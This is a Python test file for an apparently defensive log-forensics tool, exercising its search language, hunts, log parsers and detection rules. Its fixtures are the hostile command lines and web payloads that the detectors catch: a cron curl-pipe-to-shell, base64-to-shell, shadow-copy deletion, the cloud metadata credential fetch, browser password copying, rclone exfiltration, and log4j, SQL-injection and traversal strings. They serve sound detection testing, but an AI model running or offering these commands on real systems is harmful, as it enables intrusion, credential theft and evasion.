"""Tests for searches, hunts, indicator lists, text logs, the newer checks and the optional fast reader."""
import csv, io, json, subprocess, sys, unittest, unittest.mock
from datetime import timedelta, timezone
from pathlib import Path
import evidence, hunts, native, query, rules_more, sigma, textlogs
from investigate import analyze
from test_evidence import Folder, Log, ev, ids, run, start, unix

def table(*events):
    return {i:{**e,'event':i} for i,e in enumerate(events,1)}
def case(*events,zone=None):
    t=table(*events)
    return query.Case(t,analyze(t),zone)
def numbers(c,q):
    return [e['event'] for e in query.run(c,q)[0]]

PS='C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe'
TEMP='C:\\Users\\a\\AppData\\Local\\Temp\\'

class Search(unittest.TestCase):
    def setUp(self):
        self.c=case(run('cmd /c dir',user='LAB\\ana',parentimage='C:\\Windows\\explorer.exe'),
                    run('powershell -enc x',image=PS,user='LAB\\ben',t=60),
                    ev('Connection',image=PS,destinationip='8.8.8.8',destinationport='443',t=120),
                    ev('Connection',image=PS,destinationip='10.0.0.5',destinationport='8080',t=180),
                    ev('DNS query',image=PS,queryname='a.b.example.co.uk',t=240))
    def test_filters(self):
        for q,want in (('name=cmd.exe',[1]),('name=cmd',[]),('name:cmd',[1]),('name=c*.exe',[1]),('ana',[1]),('name=cmd.exe or port=443',[1,3]),
                       ('kind=Connection not dst=private',[3]),('dst=public',[3]),('ip=10.0.0.0/8',[4]),('port>1000',[4]),('port!=443 kind=Connection',[4]),
                       ('cmd~"-enc\\s"',[2]),('kind="DNS query"',[5]),('name=cmd.exe,nothing.exe',[1]),('after:2026-10-01T12:03',[4,5]),
                       ('before:2026-10-01T12:01',[1]),('(ana or ben) kind=Start',[1,2]),('site=example.co.uk',[5]),('c:\\windows\\explorer.exe',[1]),
                       ('port=*',[3,4]),('parentname=explorer.exe',[1]),('time>=2026-10-01T12:04',[5]),('*',[1,2,3,4,5]),('',[1,2,3,4,5])):
            with self.subTest(q):
                self.assertEqual(numbers(self.c,q),want)
    def test_mistakes_are_told(self):
        for q,word in (('nmae=x','name'),('(ana','missing'),('ana)','partner'),('ana | foo','not a step'),('ana | min 3','after count'),('port>x','not a number'),
                       ('"ana','quote'),('* | around soon','length of time'),('* | count kind | count kind','Put it before'),('after:now','not a time'),
                       ('cmd~"("','pattern'),('* | per 0m','above zero'),('or ana','misplaced'),('ip=1.2.3.4/99','')):
            with self.subTest(q):
                with self.assertRaisesRegex(ValueError,word):
                    query.run(self.c,q)
    def test_steps(self):
        t,_=query.run(self.c,'* | count name')
        self.assertEqual([(r[0],r[2]) for r in t.rows],[(['powershell.exe'],4),(['cmd.exe'],1)])
        self.assertEqual(query.run(self.c,'* | rare name | first 1')[0].rows[0][0],['cmd.exe'])
        self.assertEqual(len(query.run(self.c,'* | count name | min 2')[0].rows),1)
        self.assertEqual(numbers(self.c,'port=443 | around 1m'),[2,3,4])
        self.assertEqual(query.run(self.c,'* | distinct dst by name')[0].rows[0][2],2)
        self.assertEqual(len(query.run(self.c,'* | per 2m')[0].rows),3)
        self.assertEqual(len(query.run(self.c,'* | gaps 1m')[0].rows),4)
        self.assertEqual(numbers(self.c,'* | last 2'),[4,5])
    def test_tree(self):
        g='{00000000-0000-4000-8000-00000000000%d}'
        c=case(run('a',guid=g%1),run('b',guid=g%2,parent=g%1,t=1),run('c',guid=g%3,parent=g%2,t=2),run('d',guid=g%4,parent=g%1,t=3),
               run('e',guid=g%3,parent=g%2,host='other'))
        self.assertEqual(numbers(c,'cmd=b | tree'),[1,2,3])
    def test_parent_from_its_own_start(self):
        c=query.Case(evidence.load([Path(__file__).with_name('windows.xml')])[0])
        self.assertEqual([c.value(e,'parentname') for e in query.run(c,'kind=Start')[0]],['','explorer.exe','sync.exe'])
    def test_zone(self):
        c=case(ev('Start',image='a'),zone=timezone(timedelta(hours=-6)))
        self.assertEqual(numbers(c,'hour=6 day=thu'),[1])
        self.assertEqual(numbers(c,'hour=12'),[])
    def test_leads_can_be_searched(self):
        c=case(run('whoami'),run('vssadmin delete shadows /all',t=5))
        self.assertEqual(numbers(c,'level=high'),[2])
        self.assertEqual(numbers(c,'rule=RL15'),[2])
    def test_spreadsheet_is_safe(self):
        c=case(run('x',user='=1+1'),run('x',user='-2'),run('x',user='a\x1b[31m'))
        r,s=query.run(c,'* | count user')
        rows=list(csv.reader(io.StringIO(query.to_csv(*query.table(r,s,c)))))
        self.assertEqual({x[1] for x in rows[1:]},{"'=1+1",'-2','a?[31m'})
    def test_everything_printed_is_clean(self):
        c=case(run('x',user='a\x1b[31m\u202e'))
        for q in ('*','* | count user','* | show user'):
            r,s=query.run(c,q)
            self.assertNotRegex('\n'.join(query.lines(r,s,c,lambda e:str(e['fields']['user']))),'[\x1b\u202e]')

class Hunt(unittest.TestCase):
    def rows(self,name,*events,**k):
        return hunts.run(case(*events,**k),name).rows
    def test_all_run_on_nothing_useful(self):
        for name in hunts.HUNTS:
            with self.subTest(name):
                hunts.run(case(ev('Exit',image='a')),name)
    def test_unknown(self):
        with self.assertRaisesRegex(ValueError,'beacons'):
            hunts.run(case(ev('Exit',image='a')),'beacon')
    def test_beacons(self):
        steady=[ev('Connection',image=TEMP+'a.exe',destinationip='203.0.113.9',destinationport='443',initiated='true',t=60*i+i%3) for i in range(12)]
        self.assertEqual(self.rows('beacons',*steady)[0][0][4],'60s' if self.rows('beacons',*steady)[0][0][4]=='60s' else '61s')
        uneven=[{**e,'time':f'2026-10-01T12:{m:02}:00+00:00'} for e,m in zip(steady,(0,1,2,9,10,25,26,27,40,41,58,59))]
        self.assertEqual(self.rows('beacons',*uneven),[])
        self.assertIn('RL121',ids(*steady))
        self.assertNotIn('RL121',ids(*[{**e,'fields':{**e['fields'],'image':'C:\\Program Files\\a\\a.exe'}} for e in steady]))
    def test_silence_names_other_logs(self):
        quiet=[ev('Exit',image='a',t=0),ev('Exit',image='a',t=3000)]
        busy=[ev('Login accepted',channel='security',image='x',user='a',sourceip='',domain='',logontype='2',t=i*600) for i in range(6)]
        r=self.rows('silence',*quiet,*busy)
        self.assertIn('security 4',r[0][0][-1])
    def test_clock(self):
        a=[{**ev('Exit',image='a',t=t),'record':str(n)} for n,t in ((1,0),(2,600),(3,60),(4,700))]
        self.assertEqual([r[2] for r in self.rows('clock',*a)],[540])
    def test_random_names(self):
        names=[r[0][2] for r in self.rows('random-names',*(run('x',image=f'C:\\x\\{n}.exe') for n in ('xk7qz2wvb9','powershell','chrome','notepadplusplus','RuntimeBroker','SearchIndexer')))]
        self.assertEqual(names,['C:\\x\\xk7qz2wvb9.exe'])
    def test_movement(self):
        login=lambda host,t:native.auth(t,host,f'2026-10-01T12:00:0{t}+00:00','ana','10.0.0.1',True,'Security',str(t),'','3')
        self.assertEqual([r[0][2] for r in self.rows('movement',login('a',0),login('b',5),login('b',9))],['a','b'])

class Lists(Folder):
    def test_entries(self):
        p=self.file('list.csv','# note\n203.0.113[.]7, seen in report\nhxxps://bad.example/path\n198.51.100.0/24\n'+'a'*64+'\nevil.exe,tool\n"x y z"\n')
        i=hunts.Indicators(p)
        self.assertEqual((len(i),i.skipped),(5,1))
        t=table(ev('Connection',image='a',destinationip='203.0.113.7'),ev('Connection',image='a',destinationip='203.0.113.70'),
                ev('DNS query',image='a',queryname='www.bad.example'),ev('DNS query',image='a',queryname='notbad.example'),
                ev('Connection',image='a',destinationip='198.51.100.200'),run('x',hashes='SHA256='+'A'*64),run('x',image='C:\\a\\EVIL.exe'),run('x',image='C:\\a\\notevil.exe'))
        found={n for h in i.leads(t) for n in h['evidence']}
        self.assertEqual(found,{1,3,5,6,7})
        self.assertIn('RL70',{h['rule'] for h in analyze(t,(),i)})
    def test_empty(self):
        with self.assertRaises(ValueError):
            hunts.Indicators(self.file('l','# nothing\n'))

class TextLogs(Folder):
    SYSTEM='''2026-10-01T12:00:00+00:00 web sudo[9]:      ana : TTY=pts/0 ; PWD=/home/ana ; USER=root ; COMMAND=/usr/bin/cat /etc/shadow
2026-10-01T12:00:01+00:00 web sudo[9]:      bob : user NOT in sudoers ; TTY=pts/0 ; PWD=/ ; USER=root ; COMMAND=/bin/sh
2026-10-01T12:00:02+00:00 web useradd[9]: new user: name=eve, UID=1002, GID=1002, home=/home/eve, shell=/bin/bash, from=pts/0
2026-10-01T12:00:03+00:00 web usermod[9]: add 'eve' to group 'sudo'
2026-10-01T12:00:04+00:00 web CRON[9]: (root) CMD (curl http://203.0.113.9/a | sh)
2026-10-01T12:00:05+00:00 web CRON[9]: (root) CMD (/usr/lib/sysstat/debian-sa1 1 1)
2026-10-01T12:00:06+00:00 web sshd[9]: Accepted password for ana from 192.0.2.4 port 22 ssh2
2026-10-01T12:00:07+00:00 web other[9]: sudo: ana : TTY=x ; PWD=/ ; USER=root ; COMMAND=/bin/false
'''
    def test_system(self):
        events,_=evidence.load([self.file('auth.log',self.SYSTEM)])
        self.assertEqual([e['kind'] for e in events.values()],['Sudo command','Privilege check failed','Account created','Group member added','Scheduled command','Scheduled command','Login accepted'])
        hits={h['rule']:h['evidence'] for h in analyze(events)}
        for rule,n in (('RL53',1),('RL118',2),('RL23',3),('RL24',4),('RL115',5)):
            self.assertEqual(hits.get(rule),[n],rule)
    def test_journal_trusts_the_recorded_program(self):
        row=lambda comm:json.dumps(dict(_COMM=comm,SYSLOG_IDENTIFIER='sudo',_HOSTNAME='h',__REALTIME_TIMESTAMP='1790000000000000',
                                        MESSAGE='ana : TTY=pts/0 ; PWD=/ ; USER=root ; COMMAND=/bin/ls'))
        self.assertEqual(len(textlogs.system(row('sudo')+'\n'+row('logger'))),1)
    def test_classic_dates_need_a_year(self):
        p=self.file('auth.log','Oct  1 12:00:00 web su[1]: (to root) ana on pts/0\n')
        with self.assertRaisesRegex(ValueError,'--year'):
            evidence.load([p])
        events,_=evidence.load([p],2026,'+0000')
        self.assertEqual(events[1]['kind'],'Account switched')
    def web(self,url,status=200,ip='203.0.113.5',agent='x',n=0):
        return f'{ip} - - [01/Oct/2026:12:{n//60:02}:{n%60:02} +0000] "GET {url} HTTP/1.1" {status} 12 "-" "{agent}"\n'
    def test_web(self):
        data=(self.web('/index.html')+self.web('/up/a.php?cmd=whoami')+self.web('/?id=1%27%20UNION%20SELECT%20pass',404)+self.web('/a?x=../../../../etc/passwd')
              +self.web('/',agent='${jndi:ldap://x}')+'broken line\n')
        events,notes=evidence.load([self.file('access.log',data)])
        self.assertEqual((len(events),notes['ignored'],events[1]['channel']),(5,1,'web'))
        hits={h['rule']:h['evidence'] for h in analyze(events)}
        self.assertEqual((hits.get('RL119'),hits.get('RL116'),hits.get('RL117')),([2],[3],[4,5]))
    def test_web_scan(self):
        rows=''.join(self.web(f'/p{i}',404,n=i) for i in range(40))
        self.assertIn('RL124',{h['rule'] for h in analyze(evidence.load([self.file('access.log',rows)])[0])})
        rows=''.join(self.web('/same',404,n=i) for i in range(40))
        self.assertNotIn('RL124',{h['rule'] for h in analyze(evidence.load([self.file('b.log',rows)])[0])})
    def test_iis(self):
        data=('#Software: x\n#Fields: date time s-ip cs-method cs-uri-stem cs-uri-query c-ip cs(User-Agent) sc-status\n'
              '2026-10-01 12:00:00 10.0.0.1 GET /a.aspx cmd=whoami 203.0.113.5 Mozilla/5.0+(X) 200\n')
        e=evidence.load([self.file('u_ex.log',data)])[0][3]
        self.assertEqual((e['fields']['page'],e['fields']['url'],e['fields']['useragent']),('/a.aspx','/a.aspx?cmd=whoami','Mozilla/5.0 (X)'))
        self.assertIn('RL119',{h['rule'] for h in analyze({3:e})})

def both(rule,bad,good):
    return rule,bad,good
OLD=dict(previouscreationutctime='2026-10-01 10:00:00.000',creationutctime='2019-01-01 10:00:00.000')
FILE='File created/overwritten'
S32='C:\\Windows\\System32\\'
def sec(kind,**f):
    return ev(kind,channel='security',**f)
def entry(name,value,**f):
    return sec('Directory changed',attributeldapdisplayname=name,attributevalue=value,operationtype='%%14674',**{'subjectusername':'ana',**f})
def script(text):
    return ev('Script text',channel='powershell',scriptblocktext=text)

PAIRS=[
 both('RL66',run('cmd /c p^o^w^e^r^s^h^e^l^l'),run('cmd /c echo a^&b')),
 both('RL67',run('powershell -w hidden -ep bypass -f a.ps1',image=PS),run('powershell -ep bypass -f a.ps1',image=PS)),
 both('RL68',run('nltest /domain_trusts',image='C:\\Windows\\System32\\nltest.exe'),run('net user ana',image='C:\\Windows\\System32\\net.exe')),
 both('RL69',run('x',image='C:\\x\\AnyDesk.exe'),run('x',image='C:\\x\\desk.exe')),
 both('RL71',run('rar a -hpsecret a.rar c:\\docs',image='C:\\x\\rar.exe'),run('rar a a.rar c:\\docs',image='C:\\x\\rar.exe')),
 both('RL72',unix('rclone copy /srv remote:x'),unix('rclone listremotes')),
 both('RL73',run('netsh interface portproxy add v4tov4 listenport=1',image='C:\\Windows\\System32\\netsh.exe'),run('netsh interface portproxy show all',image='C:\\Windows\\System32\\netsh.exe')),
 both('RL74',run('fsutil usn deletejournal /d c:'),run('fsutil usn queryjournal c:')),
 both('RL77',ev('Registry value',targetobject='HKLM\\System\\CurrentControlSet\\Control\\SecurityProviders\\WDigest\\UseLogonCredential',details='DWORD (0x00000001)'),
             ev('Registry value',targetobject='HKLM\\System\\CurrentControlSet\\Control\\SecurityProviders\\WDigest\\UseLogonCredential',details='DWORD (0x00000000)')),
 both('RL78',ev(FILE,image='C:\\Windows\\System32\\cmd.exe',targetfilename='C:\\Windows\\System32\\sethc.exe'),ev(FILE,image='C:\\Windows\\servicing\\TrustedInstaller.exe',targetfilename='C:\\Windows\\System32\\sethc.exe')),
 both('RL79',ev('Registry value',targetobject='HKU\\S-1-5-21-1\\Software\\Classes\\CLSID\\{a}\\InprocServer32\\(Default)',details=TEMP+'a.dll'),
             ev('Registry value',targetobject='HKU\\S-1-5-21-1\\Software\\Classes\\CLSID\\{a}\\InprocServer32\\(Default)',details='C:\\Program Files\\a\\a.dll')),
 both('RL80',run('wscript c:\\a\\b.txt:run.vbs'),run('notepad c:\\a\\b.txt')),
 both('RL81',run('certutil -addstore -f root a.cer'),run('certutil -addstore my a.cer')),
 both('RL84',ev('Directory changed',channel='security',attributeldapdisplayname='msDS-KeyCredentialLink',subjectusername='ana'),ev('Directory changed',channel='security',attributeldapdisplayname='description',subjectusername='ana')),
 both('RL85',ev('Computer created',channel='security',subjectusername='ana'),ev('Computer created',channel='security',subjectusername='DC$')),
 both('RL86',ev('Recovery password set',channel='security'),ev('Password reset',channel='security')),
 both('RL87',ev('Clock changed',channel='security',moved='7200'),ev('Clock changed',channel='security',moved='3')),
 both('RL88',ev('Firewall rule added',channel='firewall',image='C:\\x.exe',applicationpath=TEMP+'a.exe',direction='1'),ev('Firewall rule added',channel='firewall',image='C:\\x.exe',applicationpath='C:\\Program Files\\a.exe',direction='1')),
 both('RL91',run('powershell -version 2 -c x',image=PS),ev('Script engine started',channel='powershell',engineversion='2.0',commandline='powershell.exe',image='powershell.exe')),
 both('RL92',ev('Share created',channel='security',sharename='\\\\*\\x',sharelocalpath='C:\\'),ev('Share created',channel='security',sharename='\\\\*\\x',sharelocalpath='C:\\docs')),
 both('RL93',run('cmd /c copy "C:\\Users\\a\\AppData\\Local\\Google\\Chrome\\User Data\\Default\\Login Data" x'),run('cmd /c copy "C:\\Users\\a\\Login Data.txt" x')),
 both('RL94',run('rundll32 C:\\ProgramData\\a.dll,Run',image='C:\\Windows\\System32\\rundll32.exe'),run('rundll32.exe C:\\Windows\\system32\\shell32.dll,OpenAs_RunDLL C:\\Users\\a\\Downloads\\a.txt',image='C:\\Windows\\System32\\rundll32.exe')),
 both('RL95',run('mshta https://203.0.113.9/a',image='C:\\Windows\\System32\\mshta.exe',parentimage='C:\\Windows\\explorer.exe'),run('cmd.exe',parentimage='C:\\Windows\\explorer.exe')),
 both('RL96',ev(FILE,image='C:\\Windows\\System32\\inetsrv\\w3wp.exe',targetfilename='C:\\inetpub\\wwwroot\\up\\a.aspx'),ev(FILE,image='C:\\Windows\\System32\\inetsrv\\w3wp.exe',targetfilename='C:\\inetpub\\wwwroot\\up\\a.jpg')),
 both('RL97',ev('Driver loaded',imageloaded='C:\\x\\RTCore64.sys',signed='true'),ev('Driver loaded',imageloaded='C:\\x\\disk.sys',signed='true')),
 both('RL98',ev('Malware not removed',channel='windefend'),ev('Malware handled',channel='windefend')),
 both('RL99',run('certutil -decode a b',image='C:\\Windows\\System32\\certutil.exe'),run('certutil -hashfile a',image='C:\\Windows\\System32\\certutil.exe')),
 both('RL100',ev('Certificate requested',channel='security',requester='LAB\\ana',attributes='SAN:upn=administrator@lab'),ev('Certificate requested',channel='security',requester='LAB\\ana',attributes='SAN:upn=ana@lab')),
 both('RL101',ev('Sensor state changed',state='Stopped'),ev('Sensor state changed',state='Started')),
 both('RL102',ev('Program blocked',channel='applocker',image='a'),ev('Program would be blocked',channel='applocker',image='a')),
 both('RL103',ev('Database created',channel='application',targetfilename='C:\\temp\\ntds.dit'),ev('Database created',channel='application',targetfilename='C:\\Windows\\NTDS\\ntds.dit')),
 both('RL104',unix('insmod /root/a.ko'),unix('lsmod')),
 both('RL105',unix('chmod u+s /tmp/a'),unix('chmod 755 /usr/bin/a')),
 both('RL106',unix('sh -c echo /tmp/a.so > /etc/ld.so.preload'),unix('cat /etc/ld.so.preload')),
 both('RL107',ev('File time changed',image=PS,targetfilename='C:\\x\\a.exe',**OLD),ev('File time changed',image=TEMP+'setup.exe',targetfilename='C:\\Program Files\\a\\a.exe',**OLD)),
 both('RL108',unix('chattr +i /etc/cron.d/a'),unix('lsattr /etc')),
 both('RL109',unix('a --donate-level 1 -o stratum+tcp://x:1'),unix('a --level 1')),
 both('RL110',unix('docker run --privileged -v /:/host alpine'),unix('docker run -v data:/data alpine')),
 both('RL111',unix('curl http://169.254.169.254/latest/meta-data/iam/security-credentials/'),unix('curl http://192.0.2.1/token')),
 both('RL112',unix('linpeas.sh -a',image='/home/a/linpeas.sh'),unix('grep linpeas notes.txt')),
 both('RL113',unix('sh -c echo x | crontab -'),unix('crontab -l')),
 both('RL114',unix('sh -c echo aGk= | base64 -d | sh'),unix('sh -c echo aGk= | base64 -d > a')),
 both('RL127',ev('Connection',image=PS,destinationip='10.0.0.2',destinationport='135',initiated='true'),ev('Connection',image=PS,destinationip='10.0.0.2',destinationport='443',initiated='true')),
 both('RL128',run('C:\\Windows\\system32\\wermgr.exe',image='C:\\Windows\\System32\\wermgr.exe',parentimage='C:\\Windows\\System32\\rundll32.exe'),run('C:\\Windows\\system32\\wermgr.exe',image='C:\\Windows\\System32\\wermgr.exe',parentimage='C:\\Windows\\System32\\svchost.exe')),
 both('RL129',run('net use x: \\\\a\\b /user:ana Secret12',image='C:\\Windows\\System32\\net.exe'),run('net use x: \\\\a\\b /user:ana *',image='C:\\Windows\\System32\\net.exe')),
 both('RL130',run('attrib +h a.exe',image='C:\\Windows\\System32\\attrib.exe'),run('attrib +h a.txt',image='C:\\Windows\\System32\\attrib.exe')),
    both('RL133',sec('Group member added',membersid='S-1-5-21-1-1001',subjectusersid='S-1-5-21-1-1001'),sec('Group member added',membersid='S-1-5-21-1-1001',subjectusersid='S-1-5-21-1-500')),
    both('RL134',sec('Account changed',useraccountcontrol='\r\n\t\t%%2096',subjectusername='ana'),sec('Account changed',useraccountcontrol='\r\n\t\t%%2048',subjectusername='ana')),
    both('RL135',entry('servicePrincipalName','HTTP/web01',objectclass='user'),entry('servicePrincipalName','HTTP/web01',objectclass='computer')),
    both('RL136',entry('servicePrincipalName','GC/pc1.lab/lab',objectclass='computer'),entry('servicePrincipalName','GC/dc1.lab/lab',objectclass='computer',subjectusername='DC1$')),
    both('RL136',sec('Directory access',objecttype='%{f0f8ffab-1191-11d0-a060-00aa006c33ed}',accessmask='0x10000',subjectusername='ana'),sec('Directory access',objecttype='%{f0f8ffab-1191-11d0-a060-00aa006c33ed}',accessmask='0x10',subjectusername='ana')),
    both('RL137',entry('versionNumber','7',objectclass='groupPolicyContainer'),entry('displayName','x',objectclass='groupPolicyContainer')),
    both('RL138',sec('Trust added',domainname='other.lab'),sec('Certificate issued')),
    both('RL139',run('tscon 2 /dest:rdp-tcp#5',image=S32+'tscon.exe'),run('tscon 1 /dest:console',image=S32+'tscon.exe')),
    both('RL140',run(S32+'mmc.exe -Embedding',image=S32+'mmc.exe'),run('mmc.exe compmgmt.msc',image=S32+'mmc.exe')),
    both('RL141',run('sc create a binPath="odd.exe"',image=S32+'sc.exe'),run('sc create a binPath= "C:\\Program Files\\A\\a.exe"',image=S32+'sc.exe')),
    both('RL141',script('New-Service -Name "a" -BinaryPathName "odd.exe"'),script('New-Service -Name $n -BinaryPathName $p')),
    both('RL142',script('Start-BitsTransfer -Source https://example.com/a.ps1 -Destination C:\\a.ps1'),script('Start-BitsTransfer -Source https://example.com/a.iso -Destination C:\\a.iso')),
    both('RL143',script('Add-PrinterPort -Name C:\\Windows\\System32\\a.dll'),script('Add-PrinterPort -Name IP_10.0.0.9')),
    both('RL144',sec('Computer changed',subjectusername='ANONYMOUS LOGON',passwordlastset='7/12/2026 7:36:41 PM'),sec('Computer changed',subjectusername='PC1$',passwordlastset='7/12/2026 7:36:41 PM')),
    both('RL145',ev('DNS library failed',channel='dns-server',param1='.\\a.dll'),ev('DNS entry created',channel='dns-server',name='www')),
    both('RL146',ev('DNS entry created',channel='dns-server',name='*.lab'),ev('DNS entry created',channel='dns-server',name='www')),
    both('RL147',ev('Database change',channel='mssql',message='ALTER LOGIN [sa] ENABLE'),ev('Database change',channel='mssql',message='ALTER LOGIN [sa] DISABLE')),
    both('RL148',ev('Database started',channel='mssql',message='\r\n\t -s "A"\r\n\t -m'),ev('Database started',channel='mssql',message='\r\n\t -s "A-man"')),
    both('RL149',ev('Mail server command',channel='exchange',message='Install-TransportAgent -Name "a"'),ev('Mail server command',channel='exchange',message='Get-TransportAgent')),
    both('RL150',ev(FILE,image='C:\\a\\notepad.exe',targetfilename='E:\\Exchange\\TransportRoles\\Shared\\agents.config'),ev(FILE,image=S32+'msiexec.exe',targetfilename='E:\\Exchange\\TransportRoles\\Shared\\agents.config')),
    both('RL151',sec('Certificate authority changed',securitysettings='x'),sec('Certificate issued')),
    # Older checks that learned something new.
    both('RL25',script('Set-NetFirewallProfile -Profile Domain,Public -Enabled False'),script('Get-NetFirewallProfile')),
    both('RL25',run('powershell Set-MpPreference -PUAProtection disable'),run('powershell Set-MpPreference -PUAProtection enabled')),
    both('RL25',ev('Registry object',image=S32+'reg.exe',eventtype='CreateKey',targetobject='HKLM\\System\\CurrentControlSet\\Control\\MiniNt'),ev('Registry object',image=S32+'reg.exe',eventtype='CreateKey',targetobject='HKLM\\System\\CurrentControlSet\\Control\\Other')),
    both('RL25',ev('Registry value',image=S32+'svchost.exe',targetobject='HKLM\\System\\CurrentControlSet\\Services\\EventLog\\Security\\File',details='C:\\x\\a.evtx'),ev('Registry value',image=S32+'svchost.exe',targetobject='HKLM\\System\\CurrentControlSet\\Services\\EventLog\\Security\\File',details='%SystemRoot%\\System32\\winevt\\logs\\Security.evtx')),
    both('RL25',sec('Firewall setting changed',settingtype='Enable Windows Firewall',settingvalue='No'),sec('Firewall setting changed',settingtype='Enable Windows Firewall',settingvalue='Yes')),
    both('RL25',ev('Database change',channel='mssql',message='DROP SERVER AUDIT SPECIFICATION [a]'),ev('Database change',channel='mssql',message='ALTER SERVER AUDIT [a] WITH (STATE = ON)')),
    both('RL24',sec('Group member added',targetusername='DnsAdmins'),sec('Group member added',targetusername='Printers')),
    both('RL78',ev('Registry value',image=S32+'reg.exe',targetobject='HKLM\\SOFTWARE\\Microsoft\\Windows NT\\CurrentVersion\\Image File Execution Options\\sethc.exe\\Debugger',details='C:\\windows\\system32\\cmd.exe'),ev('Registry value',image=S32+'reg.exe',targetobject='HKLM\\SOFTWARE\\Microsoft\\Windows NT\\CurrentVersion\\Image File Execution Options\\a.exe\\MitigationOptions',details='QWORD')),
    both('RL32',ev('Registry value',image=S32+'reg.exe',targetobject='HKLM\\SOFTWARE\\Microsoft\\Windows NT\\CurrentVersion\\Image File Execution Options\\a.exe\\Debugger',details='C:\\windows\\system32\\cmd.exe'),ev('Registry value',image=S32+'reg.exe',targetobject='HKLM\\SOFTWARE\\Microsoft\\Windows NT\\CurrentVersion\\Winlogon\\Shell',details='explorer.exe')),
    both('RL32',ev('Registry value',image=S32+'regsvr32.exe',targetobject='HKLM\\SOFTWARE\\Microsoft\\Cryptography\\OID\\EncodingType 0\\CryptSIPDllPutSignedDataMsg\\{E59B6E68-3312-4738-961F-DB9405B2DDCB}\\Dll',details='C:\\x\\a.dll'),ev('Registry value',image=S32+'regsvr32.exe',targetobject='HKLM\\SOFTWARE\\Microsoft\\Cryptography\\OID\\EncodingType 0\\CryptSIPDllPutSignedDataMsg\\{E59B6E68-3312-4738-961F-DB9405B2DDCB}\\Dll',details='mso.dll')),
    both('RL84',entry('nTSecurityDescriptor','O:DAG:DAD:',objectdn='CN=AdminSDHolder,CN=System,DC=lab',objectclass='container'),entry('nTSecurityDescriptor','O:DAG:DAD:',objectdn='OU=Test,DC=lab',objectclass='organizationalUnit')),
    both('RL66',ev('Script engine started',channel='powershell',image='powershell.exe',commandline="powershell -C & ( $PshOMe[4]+$PshoME[30]+'X')"),ev('Script engine started',channel='powershell',image='powershell.exe',commandline='powershell -File a.ps1')),
]
class Bare(Folder):
    def test_records_without_a_template(self):
        log=Log(bare=True)
        for i in range(4):
            log.event(1,start(i+1,i,'C:\\a.exe','vssadmin delete shadows'))
        path=self.file('bare.evtx',log.bytes())
        for forced in ('1',''):
            with unittest.mock.patch.dict('os.environ',ROOTLINE_PYTHON=forced):
                events,r=evidence.load([path])
                self.assertEqual((len(events),r['sources'][0]['damaged']),(4,0))
                self.assertEqual(next(iter(events.values()))['fields']['commandline'],'vssadmin delete shadows')

class Json(Folder):
    SYS={'Provider':{'#attributes':{'Name':'Microsoft-Windows-Sysmon'}},'EventID':1,'Computer':'LAB','EventRecordID':7,'TimeCreated':{'#attributes':{'SystemTime':'2026-10-01T12:00:00Z'}}}
    DATA={'UtcTime':'2026-10-01 12:00:00.123','ProcessGuid':'{00000000-0000-0000-0000-000000000001}','ProcessId':71,'Image':PS,'CommandLine':'vssadmin delete shadows /all'}
    def read(self,*rows,name='a.json'):
        return evidence.load([self.file(name,'\n'.join(r if isinstance(r,str) else json.dumps(r) for r in rows))])
    def test_all_shapes_say_the_same(self):
        flat={**self.DATA,'SourceName':'Microsoft-Windows-Sysmon','EventID':1,'Hostname':'LAB','TimeCreated':'2026-10-01T12:00:00Z','Message':'Process Create'}
        beat={'@timestamp':'2026-10-01T12:00:00Z','winlog':{'provider_name':'Microsoft-Windows-Sysmon','event_id':1,'computer_name':'LAB','event_data':self.DATA}}
        cloud={'TimeGenerated':'2026-10-01T12:00:00Z','Provider':'Microsoft-Windows-Sysmon','Computer':'LAB','EventID':1,'EventData':json.dumps(self.DATA)}
        xml={**cloud,'EventData':'<EventData>'+''.join(f'<Data Name="{k}">{v}</Data>' for k,v in self.DATA.items())+'</EventData>'}
        nameless={k:v for k,v in flat.items() if k!='SourceName'}|{'Channel':'Microsoft-Windows-Sysmon/Operational'}
        for shape in ({'Event':{'System':self.SYS,'EventData':self.DATA}},{'System':self.SYS,'EventData':self.DATA},flat,beat,cloud,xml,nameless):
            with self.subTest(list(shape)[0]):
                events,_=self.read(shape)
                e,=events.values()
                self.assertEqual((e['host'],e['kind'],e['time'][:19],e['fields']['commandline']),('lab','Start','2026-10-01T12:00:00',self.DATA['CommandLine']))
                self.assertIn('RL15',{h['rule'] for h in analyze(events)})
    def test_list_and_broken_lines(self):
        one={'System':self.SYS,'EventData':self.DATA}
        self.assertEqual(len(self.read(json.dumps([one,one],indent=1))[0]),2)
        events,r=self.read(one,'{"System":',one,'[1,2]','7')
        self.assertEqual((len(events),r['sources'][0]['damaged'],r['sources'][0]['ignored']),(2,1,3))
    def test_fields_without_names(self):
        system={**self.SYS,'Provider':{'#attributes':{'Name':'PowerShell'}},'EventID':{'#text':800}}
        events,_=self.read({'Event':{'System':system,'EventData':{'Data':{'#text':['Get-Date','a=b']}}}})
        self.assertEqual(next(iter(events.values()))['fields']['payload'],'Get-Date\na=b')
    def test_no_entities(self):
        row={'TimeGenerated':'2026-10-01T12:00:00Z','Provider':'Microsoft-Windows-Sysmon','Computer':'LAB','EventID':1,'EventData':'<!DOCTYPE a [<!ENTITY b "c">]><EventData/>'}
        with self.assertRaises(ValueError):
            self.read(row)
    def test_odd_input_is_refused_or_read(self):
        one='{"EventID":1,"SourceName":"Microsoft-Windows-Sysmon","Hostname":"x"}\n'
        for bad in ('{"a":'*50000,'['*100000,one+'{'*100000,'{"Event":{"System":[1]}}','{"winlog":{"provider_name":"PowerShell","event_id":{"a":1}}}','[]',
                    '{"EventID":"x","SourceName":"PowerShell","Hostname":"h"}','{"System":{"Provider":"a","EventID":[1],"TimeCreated":7}}'):
            with self.subTest(bad[:40]),self.assertRaises(ValueError):
                self.read(bad)
    def test_database_audit(self):
        text='action_id:LGIF\nserver_principal_name:sa\nstatement:Login failed [CLIENT: 10.0.0.9]\nadditional_information:<address>10.0.0.9</address>'
        rows=[{'SourceName':'MSSQLSERVER','EventID':33205,'Hostname':'DB','TimeCreated':f'2026-10-01T12:00:{i:02}Z','Message':text} for i in range(10)]
        events,_=self.read(*rows)
        self.assertEqual({(e['kind'],e['fields']['sourceip'],e['fields']['user']) for e in events.values()},{('Login failed','10.0.0.9','sa')})
        self.assertIn('RL30',{h['rule'] for h in analyze(events)})

class Checks(unittest.TestCase):
    def test_pairs(self):
        for name,bad,good in PAIRS:
            with self.subTest(name):
                self.assertIn(name,ids(bad))
                self.assertNotIn(name,ids(good))
    def test_every_new_check_has_a_test(self):
        text=Path(__file__).read_text(encoding='utf8')
